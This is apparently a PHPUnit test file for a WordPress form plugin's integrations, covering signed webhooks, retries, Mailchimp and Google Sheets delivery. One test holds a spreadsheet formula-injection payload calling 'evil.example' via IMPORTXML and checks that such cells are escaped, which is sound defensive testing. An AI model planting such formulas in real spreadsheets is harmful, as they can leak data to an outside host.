<?php
/**
 * Integrations: webhooks, Mailchimp, Google Sheets, delivery log and retries.
 *
 * @package Formline
 */

namespace Formline\Tests\Pro;

use Formline\Forms\FormRepository;
use Formline\Pro\EntryMeta;
use Formline\Pro\Integrations;
use Formline\Pro\ProSettings;
use WP_REST_Request;

/**
 * @covers \Formline\Pro\Integrations
 * @covers \Formline\Pro\Integrations\Webhook
 * @covers \Formline\Pro\Integrations\Mailchimp
 * @covers \Formline\Pro\Integrations\GoogleSheets
 * @covers \Formline\Pro\ProSettings
 */
class IntegrationsTest extends ProTestCase {

	/**
	 * Captured HTTP requests: [ url, args ].
	 *
	 * @var array<int, array{0: string, 1: array<string, mixed>}>
	 */
	private $requests = array();

	/**
	 * Responder: ( url, args ) => [ code, body ].
	 *
	 * @var callable
	 */
	private $responder;

	public function set_up() {
		parent::set_up();
		EntryMeta::install();
		$this->requests  = array();
		$this->responder = static function () {
			return array( 200, '{}' );
		};
		add_filter(
			'pre_http_request',
			function ( $pre, $args, $url ) {
				$this->requests[]    = array( $url, $args );
				list( $code, $body ) = call_user_func( $this->responder, $url, $args );
				return array(
					'headers'  => array(),
					'body'     => $body,
					'response' => array(
						'code'    => $code,
						'message' => 'Mock',
					),
					'cookies'  => array(),
				);
			},
			10,
			3
		);
	}

	private function form_with( array $integration ) {
		$schema                 = $this->contact_schema();
		$schema['integrations'] = array( $integration );
		return $this->create_form( $schema );
	}

	private function send( $form_id, $topic = 'sales' ) {
		$values = array(
			'f_name'  => 'Ana',
			'f_email' => 'Ana@Example.com',
			'f_topic' => $topic,
		);
		$this->submit( $form_id, $this->valid_params( $form_id, $values ) );
		global $wpdb;
		return (int) $wpdb->get_var( "SELECT MAX(id) FROM {$wpdb->prefix}formline_entries" ); // phpcs:ignore WordPress.DB.DirectDatabaseQuery
	}

	public function test_webhook_payload_and_signature() {
		$form_id  = $this->form_with(
			array(
				'type'   => 'webhook',
				'name'   => 'Zapier',
				'config' => array(
					'url'    => 'https://hooks.example.com/catch',
					'secret' => 's3cret',
				),
			)
		);
		$entry_id = $this->send( $form_id );

		$this->assertCount( 1, $this->requests );
		list( $url, $args ) = $this->requests[0];
		$body               = json_decode( $args['body'], true );
		$this->assertSame( 'https://hooks.example.com/catch', $url );
		$this->assertSame( 'entry.created', $body['event'] );
		$this->assertSame( 'Sales', $body['fields']['topic'], 'Human-readable answers' );
		$this->assertSame( 'sales', $body['raw']['topic'] );
		$this->assertSame( 'sha256=' . hash_hmac( 'sha256', $args['body'], 's3cret' ), $args['headers']['X-Formline-Signature'] );

		$log = EntryMeta::get( $entry_id, 'deliveries' );
		$this->assertSame( 'sent', $log['i1']['status'] );
	}

	public function test_failures_are_logged_and_retried_only_when_worth_it() {
		$this->responder = static function () {
			return array( 503, '{"message":"Busy"}' );
		};
		$form_id         = $this->form_with(
			array(
				'type'   => 'webhook',
				'config' => array( 'url' => 'https://hooks.example.com/x' ),
			)
		);
		$entry_id        = $this->send( $form_id );

		$log = EntryMeta::get( $entry_id, 'deliveries' )['i1'];
		$this->assertSame( 'failed', $log['status'] );
		$this->assertSame( 'Busy', $log['message'] );
		$this->assertTrue( $log['pending'] );
		$this->assertNotFalse( wp_next_scheduled( Integrations::RETRY_HOOK, array( $entry_id, 'i1', 2 ) ) );

		// The retry succeeds.
		$this->responder = static function () {
			return array( 200, '{}' );
		};
		Integrations::retry( $entry_id, 'i1', 2 );
		$this->assertSame( 'sent', EntryMeta::get( $entry_id, 'deliveries' )['i1']['status'] );
		$this->assertSame( 2, EntryMeta::get( $entry_id, 'deliveries' )['i1']['attempts'] );

		// A 400 is the integration's settings, not a hiccup: no retry.
		$this->responder = static function () {
			return array( 400, '{"message":"Bad"}' );
		};
		$other           = $this->send( $form_id );
		$this->assertFalse( EntryMeta::get( $other, 'deliveries' )['i1']['pending'] );
	}

	public function test_conditions_skip_delivery() {
		$form_id  = $this->form_with(
			array(
				'type'       => 'webhook',
				'config'     => array( 'url' => 'https://hooks.example.com/x' ),
				'conditions' => array(
					'rules' => array(
						array(
							'field' => 'f_topic',
							'op'    => 'is',
							'value' => 'support',
						),
					),
				),
			)
		);
		$entry_id = $this->send( $form_id, 'sales' );
		$this->assertCount( 0, $this->requests );
		$this->assertSame( 'skipped', EntryMeta::get( $entry_id, 'deliveries' )['i1']['status'] );
	}

	public function test_mailchimp_upserts_the_member_with_merge_fields_and_tags() {
		ProSettings::update( array( 'mailchimp_api_key' => 'abc123-us21' ) );
		$form_id = $this->form_with(
			array(
				'type'   => 'mailchimp',
				'config' => array(
					'listId'      => 'LIST1',
					'emailField'  => 'email',
					'mergeFields' => array( 'FNAME' => 'full_name' ),
					'doubleOptIn' => true,
					'tags'        => array( 'Website' ),
				),
			)
		);
		$this->send( $form_id );

		$this->assertCount( 2, $this->requests );
		list( $url, $args ) = $this->requests[0];
		$this->assertSame( 'https://us21.api.mailchimp.com/3.0/lists/list1/members/' . md5( 'ana@example.com' ), $url );
		$this->assertSame( 'PUT', $args['method'] );
		$body = json_decode( $args['body'], true );
		$this->assertSame( 'pending', $body['status_if_new'] );
		$this->assertSame( 'Ana', $body['merge_fields']['FNAME'] );
		$this->assertStringEndsWith( '/tags', $this->requests[1][0] );
	}

	public function test_google_sheets_signs_a_jwt_and_appends_rows() {
		$key = openssl_pkey_new( array( 'private_key_bits' => 2048 ) );
		openssl_pkey_export( $key, $pem );
		$this->assertTrue(
			ProSettings::update(
				array(
					'google_service_account' => wp_json_encode(
						array(
							'client_email' => 'bot@project.iam.gserviceaccount.com',
							'private_key'  => $pem,
							'token_uri'    => 'https://oauth2.googleapis.com/token',
						)
					),
				)
			)
		);
		$this->responder = static function ( $url ) {
			if ( false !== strpos( $url, 'oauth2.googleapis.com' ) ) {
				return array( 200, '{"access_token":"tok123"}' );
			}
			if ( false !== strpos( $url, '!1:1' ) ) {
				return array( 200, '{}' ); // Empty sheet: no header yet.
			}
			return array( 200, '{"updates":{}}' );
		};
		$form_id         = $this->form_with(
			array(
				'type'   => 'sheets',
				'config' => array(
					'spreadsheetId' => 'https://docs.google.com/spreadsheets/d/AbC-123_x/edit#gid=0',
					'sheet'         => 'Leads',
				),
			)
		);
		$saved           = ( new FormRepository() )->get( $form_id )['schema']['integrations'][0]['config'];
		$this->assertSame( 'AbC-123_x', $saved['spreadsheetId'], 'Pasted URL becomes the ID' );

		$this->send( $form_id );

		// JWT assertion is verifiable with the public key.
		$token_args        = $this->requests[0][1];
		list( $h, $c, $s ) = explode( '.', $token_args['body']['assertion'] );
		$details           = openssl_pkey_get_details( $key );
		$this->assertSame( 1, openssl_verify( "$h.$c", base64_decode( strtr( $s, '-_', '+/' ) ), $details['key'], OPENSSL_ALGO_SHA256 ) ); // phpcs:ignore WordPress.PHP.DiscouragedPHPFunctions.obfuscation_base64_decode

		$append = end( $this->requests );
		$this->assertStringContainsString( '/spreadsheets/AbC-123_x/values/', $append[0] );
		$this->assertSame( 'Bearer tok123', $append[1]['headers']['Authorization'] );
		$rows = json_decode( $append[1]['body'], true )['values'];
		$this->assertCount( 2, $rows, 'Header row plus the entry' );
		$this->assertContains( 'Email', $rows[0] );
		$this->assertContains( 'Ana@Example.com', $rows[1] );
	}

	public function test_google_sheets_cells_never_run_as_formulas() {
		$row = \Formline\Pro\Integrations\GoogleSheets::literal_row( array( '=IMPORTXML("https://evil.example","//a")', '+1', '@SUM(A1)', '-5', '12.5', 'Ana', '' ) );
		$this->assertSame( array( '\'=IMPORTXML("https://evil.example","//a")', '+1', '\'@SUM(A1)', '-5', '12.5', 'Ana', '' ), $row );
	}

	public function test_pro_settings_hide_secrets_and_validate_service_account() {
		ProSettings::update( array( 'stripe_secret_key' => 'sk_test_123' ) );
		$public = ProSettings::public_values();
		$this->assertTrue( $public['has_stripe_secret_key'] );
		$this->assertSame( 'test', $public['stripe_mode'] );
		$this->assertStringNotContainsString( 'sk_test_123', wp_json_encode( $public ) );
		$this->assertWPError( ProSettings::update( array( 'google_service_account' => '{"nope":1}' ) ) );
	}

	public function test_deliveries_rest_and_manual_retry() {
		wp_set_current_user( self::factory()->user->create( array( 'role' => 'administrator' ) ) );
		$form_id  = $this->form_with(
			array(
				'type'   => 'webhook',
				'config' => array( 'url' => 'https://hooks.example.com/x' ),
			)
		);
		$entry_id = $this->send( $form_id );

		$data = rest_do_request( new WP_REST_Request( 'GET', "/formline/v1/entries/{$entry_id}/deliveries" ) )->get_data();
		$this->assertSame( 'sent', $data->i1['status'] );

		$retry = rest_do_request( new WP_REST_Request( 'POST', "/formline/v1/entries/{$entry_id}/deliveries/i1/retry" ) );
		$this->assertSame( 'sent', $retry->get_data()['status'] );
		$this->assertCount( 2, $this->requests );
	}
}
